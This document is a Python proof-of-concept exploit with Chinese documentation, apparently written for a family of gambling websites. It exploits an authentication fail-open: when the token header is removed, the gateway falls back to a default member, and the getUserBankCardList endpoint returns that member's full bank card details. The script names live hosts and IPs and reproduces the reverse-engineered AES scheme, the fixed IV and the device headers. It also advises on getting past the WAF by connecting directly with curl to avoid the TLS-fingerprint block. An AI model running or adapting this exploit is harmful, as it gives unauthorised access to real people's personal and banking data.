#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
同族博彩站群 /hall/api (finance-center) —— token 头整字段删除触发身份回落（fail-open）
零凭据读取默认/试玩会员的提现收款银行卡完整 PII。

=====================================================================
一句话结论
=====================================================================
请求头 token 【整字段删除】时，/hall/api 网关不 fail-close，而是回落成库内
默认/试玩会员身份；finance-center 的 getUserBankCardList 读面又缺账户归属校验，
于是零账号零凭据可直接读出该默认会员的提现收款银行卡完整 PII
（持卡人姓名 + 完整卡号 + 开户行 + 卡种 + 默认卡标记）。

属 auth-validate control（认证/鉴权校验缺失 fail-open），不是 IDOR：
服务端根本不读客户端传入的身份参数。

已验证实例：
  * siteCode 1233 —— https://2qrk8vw7cxb.cc   (主站 82.109.168.77:57597 的 api_domain) -> 200 / 704B
  * siteCode 1382 —— https://140.150.9.179    (主站 153.43.181.9:5001 同后端)          -> 200 / 749B

=====================================================================
前置条件
=====================================================================
  1. 零账号零凭据（本漏洞即零凭据可用）
  2. python3 + pycryptodome
  3. 必须直连：curl --noproxy '*' / requests trust_env=False / urllib ProxyHandler({})
     走平台流量代理或系统代理 -> 本族 WAF 按 TLS 指纹回 403（最常见假阴性）
  4. 只打【同后端 api_domain】的 /hall/api/*（响应带 x-env-go-biz-* 头）
     打主站前端域名 -> SPA 404 / 310B 假阴性
  5. siteCode 从主站 /cocos/config_data.json（pig4cloud 默认 key thanks,pig4cloud）解出
  6. 串行，间隔 >= 2.2s；只投空体 {} 只读

=====================================================================
信道配方（chipher）
=====================================================================
  token = 站点匿名公开下发的 staticToken（前端 bundle 硬编码常量，
          只用来派生密钥，不作为身份提交）
  k1    = md5(token + md5(token)).hexdigest()[2:18]   # 16 个 ASCII 字符，禁止 bytes.fromhex
  IV    = "5421698523412578"                          # ASCII
  alg   = AES-128-CBC / ZeroPadding（明文补 \x00 到 16 的倍数）
  body  = base64(alg(json))                           # 裸 base64，不加 JSON 包装
  header= x-data-mode: chipher + Content-Type: text/plain + 完整 25 头设备族

设备头族（缺项可能被设备指纹门拦）：
  siteCode / currency:CNY / language:zh / platformType:web / domain:<host> /
  x-version:1.0.0.1 / devicetype:1 / x-object-id:(空) / browserfingerid:<hex> /
  x-device:web / deviceModel / operatingSystem / browserType / appSystem / device /
  x-request-id:<uuid> / Origin / Referer / User-Agent

=====================================================================
判据（三态必须分离，同一 endpoint 同一 body）
=====================================================================
  A 态  token: <staticToken>   -> 200 / 704B / code:1
  B 态  token 头整字段删除      -> 200 / 704B，与 A 逐字节同 md5   <= fail-open 命中
  C 态  token: <随机 GUID>      -> 200 / 128B / err_code 410099「设备已登出」 <= 控制态

  必备自证头：x-env-go-biz-finance-center: 0（证明请求真进了 finance 微服务，
  不是边缘缓存伪 200）

  双基线（同轮分离）：
    阳性 getSysInfo -> 200 + data.token 非空（网关活、同业务后端）
    阴性 随机 action  -> 404 / 9B "Not Found"（排除 WAF 伪 200 / 路由未挂载）

=====================================================================
身份回落 vs IDOR（必须做，否则会误判）
=====================================================================
  换 7 种身份选择器，body 全用 B 态（token 头删除）：
    {} / {"userId":1000000} / {"userId":"1"} / {"accountId":445601666}
    / {"username":"admin"} / {"loginName":"admin"} / {"id":9843668}
  全部返回同一张卡（同 id / 同卡号 / 同姓名），零梯度
  => 服务端不读客户端身份参数，用的是自己解析出的默认会员 => 身份回落，非 IDOR

=====================================================================
危害边界（别夸大）
=====================================================================
  同批同信道，回落身份在写面/提现面全部被业务层挡死：
    checkAddWithdrawAccountStatus  200/98B  / 41050「试玩账号无权限，请联系客服！」
    cashV3                         200/70B  / 41050「试玩账号无权限」
    withdrawAccountInfo            200/95B  / 41050「您的账号无权限，请联系客服」
    userWalletInfo                 200/111B / 41050「用户账号被拉入充值黑名单」
    walletSetting                  200/131B / 41050 同黑名单

  签名链也判否：按前端 Ig 算法（键名字典序 k=v& + &key=<sign_key> 取 md5）对
  finance/pay/wallet/no/buy 建单，明文态与 chipher 态均回 97B / 41050
  「解析包异常」，与不传 sign 同档 => 无建单权限，未取得订单号/支付地址。

  => 定级 high：完整 PII 可读 + 生产在线 + 稳定复现，
     但不是任意用户数据批量读取，也没有资金写入能力。

=====================================================================
证伪条件
=====================================================================
  1. 若 B 态返回 410099 或门档 -> fail-open 不成立（实测 200/704B 同 A）
  2. 若换身份选择器能读到不同卡号 -> 应改判 IDOR（实测 7 种全同）
  3. 若 C 态随机 token 也能成功 -> 分叉不由 token 头决定（实测 410099）

=====================================================================
用法
=====================================================================
  python3 hall_getUserBankCardList_failopen_poc.py \
      --base https://2qrk8vw7cxb.cc --site 1233 \
      --origin https://82.109.168.77:57597 [--matrix] [--diag]

  --matrix  跑 7 种身份选择器（判 IDOR vs 身份回落）
  --diag    补打写面/提现面门态（划定危害边界，只读探针）
  --delay   串行间隔，默认 2.2s
"""

import argparse
import base64
import hashlib
import json
import subprocess
import sys
import time
import uuid

try:
    from Crypto.Cipher import AES
except ImportError:
    sys.exit("需要 pycryptodome: pip install pycryptodome")

IV = b"5421698523412578"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


# ---------------------------------------------------------------- crypto

def md5hex(s):
    return hashlib.md5(s.encode()).hexdigest()


def derive_key(token):
    """k1 = md5(token + md5(token))[2:18]，16 个 ASCII 字符"""
    return md5hex(token + md5hex(token))[2:18]


def _pad(data):
    r = len(data) % 16
    return data if r == 0 else data + b"\x00" * (16 - r)


def enc(plain, key):
    return base64.b64encode(
        AES.new(key.encode(), AES.MODE_CBC, IV).encrypt(_pad(plain.encode()))
    ).decode()


def dec(b64, key):
    try:
        raw = base64.b64decode(b64)
    except Exception:
        return ""
    if not raw or len(raw) % 16:
        return ""
    return AES.new(key.encode(), AES.MODE_CBC, IV).decrypt(raw) \
              .rstrip(b"\x00").decode("utf-8", "replace")


# ---------------------------------------------------------------- http

def http_post(url, headers, body, timeout=45):
    """走 curl 子进程直连：requests/urllib 的 TLS 指纹会被本族 WAF 直接 403。"""
    cmd = ["curl", "-sk", "--noproxy", "*", "-m", str(timeout),
           "-D", "-", "-X", "POST", url, "--data-binary", "@-"]
    for k, v in headers.items():
        cmd += ["-H", "%s: %s" % (k, v)]
    r = subprocess.run(cmd, input=body.encode(), capture_output=True)
    head, _, resp = r.stdout.partition(b"\r\n\r\n")
    return head.decode("latin-1", "replace"), resp.decode("latin-1", "replace")


def status_of(hdr):
    return next((l.split()[1] for l in hdr.splitlines()
                 if l.lower().startswith("http/")), "?")


def device_headers(a, mode):
    """完整 25 头设备族。mode: plain / chipher"""
    h = {
        "siteCode": str(a.site),
        "currency": "CNY",
        "language": "zh",
        "platformType": "web",
        "domain": a.domain or a.base.split("//")[-1],
        "x-version": "1.0.0.1",
        "devicetype": "1",
        "x-object-id": "",
        "browserfingerid": uuid.uuid4().hex,
        "x-device": "web",
        "deviceModel": "Chrome 131",
        "operatingSystem": "Windows 10",
        "browserType": "Chrome",
        "appSystem": "web",
        "device": "web",
        "x-request-id": str(uuid.uuid4()),
        "Origin": a.origin,
        "Referer": a.origin.rstrip("/") + "/",
        "User-Agent": UA,
    }
    if mode == "plain":
        h["x-data-mode"] = "plain"
        h["Content-Type"] = "application/json"
    else:
        h["x-data-mode"] = "chipher"
        h["Content-Type"] = "text/plain"
    return h


def qs(a):
    return "?siteCode=%s&currency=CNY&language=zh&platformType=web" % a.site


# ---------------------------------------------------------------- probes

def get_static_token(a):
    """阳性基线：网关活 + 同业务后端 + 公开静态 token"""
    url = a.base.rstrip("/") + "/hall/api/gohal/getSysInfo" + qs(a)
    hdr, body = http_post(url, device_headers(a, "plain"), "{}")
    print("[base+] getSysInfo -> HTTP %s / %dB" % (status_of(hdr), len(body)))
    print("        env : %s" % next((l.strip() for l in hdr.splitlines()
                                     if "x-env-go-biz" in l.lower()), "(none)"))
    try:
        tok = json.loads(body)["data"]["token"]
    except Exception:
        print("[-] 取不到 data.token：非本族网关或 siteCode 与 vhost 不匹配")
        print(body[:400])
        return None
    print("[base+] staticToken = <STATIC_TOKEN> (%d chars)" % len(tok))
    return tok


def baseline_negative(a):
    """阴性基线：随机 action 应为 404，排除 WAF 伪 200 与路由未挂载"""
    act = "qaRndAct" + uuid.uuid4().hex[:12]
    url = a.base.rstrip("/") + "/hall/api/gohal/" + act + qs(a)
    hdr, body = http_post(url, device_headers(a, "chipher"), enc("{}", "0" * 16))
    print("[base-] random action -> HTTP %s / %dB / %r"
          % (status_of(hdr), len(body), body[:60]))


def call_cardlist(a, key, mode, payload="{}", tag=""):
    """
    mode:
      static -> 带站点静态 token（A 态，正常通路）
      drop   -> token 头【整字段删除】（B 态，漏洞命中）
      random -> 随机 GUID（C 态，应被 410099 拦）
    """
    url = a.base.rstrip("/") + "/hall/api/finance/certify/getUserBankCardList" + qs(a)
    h = device_headers(a, "chipher")
    if mode == "static":
        h["token"] = a.static_token
    elif mode == "random":
        h["token"] = str(uuid.uuid4())
    # mode == "drop" -> 既不设该头，也不填空值
    hdr, body = http_post(url, h, enc(payload, key))
    env = next((l.strip() for l in hdr.splitlines()
                if "x-env-go-biz" in l.lower()), "(none)")
    print("[%-5s] %-6s HTTP %s / %dB / %s"
          % (tag or "probe", mode, status_of(hdr), len(body), env))
    plain = dec(body.strip(), key)
    print("        %s" % (("plain: " + plain[:400]) if plain
                          else ("raw  : " + body.strip()[:200])))
    return plain


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="同后端网关域名，如 https://2qrk8vw7cxb.cc")
    ap.add_argument("--site", required=True, help="siteCode，如 1233")
    ap.add_argument("--origin", default="", help="主站 Origin/Referer")
    ap.add_argument("--domain", default="", help="domain 头值，默认取 base 的 host")
    ap.add_argument("--delay", type=float, default=2.2, help="串行间隔秒，建议 >=2.2")
    ap.add_argument("--matrix", action="store_true", help="跑 7 种身份选择器")
    ap.add_argument("--diag", action="store_true", help="补打写面/提现面门态")
    a = ap.parse_args()
    a.origin = a.origin or a.base

    print("== 1) 阳性基线 ==")
    a.static_token = get_static_token(a)
    if not a.static_token:
        return 1
    key = derive_key(a.static_token)
    print("[key  ] k1 = md5(token+md5(token))[2:18] = %s" % key)
    time.sleep(a.delay)

    print("\n== 2) 阴性基线 ==")
    baseline_negative(a)
    time.sleep(a.delay)

    print("\n== 3) 三态对照（同一 endpoint / 同一 body）==")
    call_cardlist(a, key, "static", tag="A")
    time.sleep(a.delay)
    call_cardlist(a, key, "drop", tag="B")     # <-- 漏洞命中态
    time.sleep(a.delay)
    call_cardlist(a, key, "random", tag="C")   # 控制态，应 410099

    if a.matrix:
        print("\n== 4) 身份选择器矩阵（全同卡 => 身份回落，非 IDOR）==")
        for s in ['{}', '{"userId":1000000}', '{"userId":"1"}',
                  '{"accountId":445601666}', '{"username":"admin"}',
                  '{"loginName":"admin"}', '{"id":9843668}']:
            time.sleep(a.delay)
            call_cardlist(a, key, "drop", s, tag="sel")

    if a.diag:
        print("\n== 5) 写面/提现面门态（只读探针，不发真实金额）==")
        for act in ["checkAddWithdrawAccountStatus", "cashV3", "withdrawAccountInfo",
                    "userWalletInfo", "walletSetting"]:
            url = a.base.rstrip("/") + "/hall/api/finance/certify/" + act + qs(a)
            hdr, body = http_post(url, device_headers(a, "chipher"), enc("{}", key))
            print("  %-32s HTTP %s / %dB / %s"
                  % (act, status_of(hdr), len(body), dec(body.strip(), key)[:110]))
            time.sleep(a.delay)

    print("""
== 判定 ==
  A 与 B 解出同一张卡 + B 回 x-env-go-biz-finance-center: 0  => fail-open 成立
  C(随机 GUID) 被 410099「设备已登出」拦                        => 分叉由 token 头取值决定
  7 种身份选择器全同卡                                         => 身份回落，非 IDOR
  写面/提现面 41050                                           => 回落身份为默认/试玩会员

== 失败常见原因（按命中率排序）==
  1. 走了代理 -> WAF 按指纹 403。必须 --noproxy '*'
  2. 打了主站前端域名 -> SPA 404/310B。要找同后端 api_domain（回 x-env-go-biz-* 头）
  3. token 头填了空串或随机值 -> 410099。必须【整字段删除】
  4. AES 未做 ZeroPadding 补齐 16 字节 / 把 md5 的 hex 当 bytes 用 -> 解析包异常
  5. siteCode 与 vhost 不匹配 -> 只回静态配置或 41009110 路由门
""")
    return 0


if __name__ == "__main__":
    sys.exit(main())